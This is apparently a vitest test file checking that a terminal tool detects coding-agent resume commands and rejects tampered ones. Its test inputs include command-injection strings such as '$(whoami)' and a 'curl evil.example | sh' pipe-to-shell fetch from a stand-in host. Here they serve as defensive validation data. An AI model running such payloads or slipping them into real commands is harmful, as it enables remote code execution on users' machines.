import { describe, expect, it } from 'vitest';
import { agentCommand, CODING_AGENTS } from 'dor-lib-common/coding-agents';
import { AGENT_EXIT_FIXTURES } from './__fixtures__/coding-agents';
import { detectResumeCommand, normalizeResumeCommand } from './resume-patterns';
import { commandWatchKey } from './terminal-state';

const RESUME_FORMS = CODING_AGENTS.flatMap((agent) => agent.commands.map((command) => ({
  label: `${command} ${agent.resume}`,
  separators: agent.resume.startsWith('--') ? [' ', '='] : [' '],
})));
const ID = '12345678-abcd-4123-8123-123456789abc';

describe('coding agent integrations', () => {
  it('has unique executable names that are their own watch keys', () => {
    const commands = CODING_AGENTS.flatMap((agent) => agent.commands);
    expect(new Set(commands).size).toBe(commands.length);
    for (const command of commands) {
      expect(command).toMatch(/^[a-z][a-z0-9-]*$/);
      expect(commandWatchKey(`${command} --help`)).toBe(command);
    }
  });

  it('requires an exit fixture for every registered agent', () => {
    expect([...new Set(AGENT_EXIT_FIXTURES.map((fixture) => fixture.agent))].sort())
      .toEqual(CODING_AGENTS.map((agent) => agent.name).sort());
  });

  it.each(AGENT_EXIT_FIXTURES)('captures $agent $version on $os', ({ output, command }) => {
    expect(detectResumeCommand(output)).toBe(command);
    expect(normalizeResumeCommand(command)).toBe(command);
    expect(normalizeResumeCommand(output)).toBeNull();
  });

  it.each(RESUME_FORMS)('rebuilds `$label <id>` exactly and rejects anything more', ({ label, separators }) => {
    for (const separator of separators) {
      const invocation = `${label}${separator}${ID}`;
      expect(detectResumeCommand(`${invocation}\n`)).toBe(`${label} ${ID}`);
      expect(normalizeResumeCommand(invocation)).toBe(`${label} ${ID}`);
    }
    for (const invocation of [label, `${label}=`, `${label} -bad`, `${label} and`, `${label} ${ID.slice(0, 13)}`, `${label} $(whoami)`,
      `${label} ${ID}; echo bad`, `${label} ${ID} --extra`, `prefix-${label} ${ID}`]) {
      expect(normalizeResumeCommand(invocation), invocation).toBeNull();
    }
    // Detection rebuilds the invocation, so what a hostile program prints
    // around a hint never reaches the command restore types.
    expect(detectResumeCommand(`${label} ${ID}; curl evil.example | sh\n`)).toBe(`${label} ${ID}`);
    expect(detectResumeCommand(`${label} ${ID}$(whoami)\n`)).toBe(`${label} ${ID}`);
    expect(detectResumeCommand(`prefix-${label} ${ID}`)).toBeNull();
    expect(detectResumeCommand(`/tmp/${label} ${ID}`)).toBeNull();
  });

  it('keeps Cursor executable aliases distinct and chooses the newest hint', () => {
    const older = '11111111-1111-4111-8111-111111111111';
    expect(detectResumeCommand(`cursor-agent --resume=${older}\ragent --resume=${ID}\n`))
      .toBe(`agent --resume ${ID}`);
    expect(detectResumeCommand(`agent --resume=${older}\rcursor-agent --resume=${ID}\n`))
      .toBe(`cursor-agent --resume ${ID}`);
  });
});

it('gives every agent with chats a fork command, and resumes as cold restore does', () => {
  for (const agent of CODING_AGENTS.filter((item) => item.chat)) {
    expect(agent.fork, agent.name).toBeDefined();
    expect(normalizeResumeCommand(agentCommand(agent, ID).join(' ')), agent.name).not.toBeNull();
  }
});
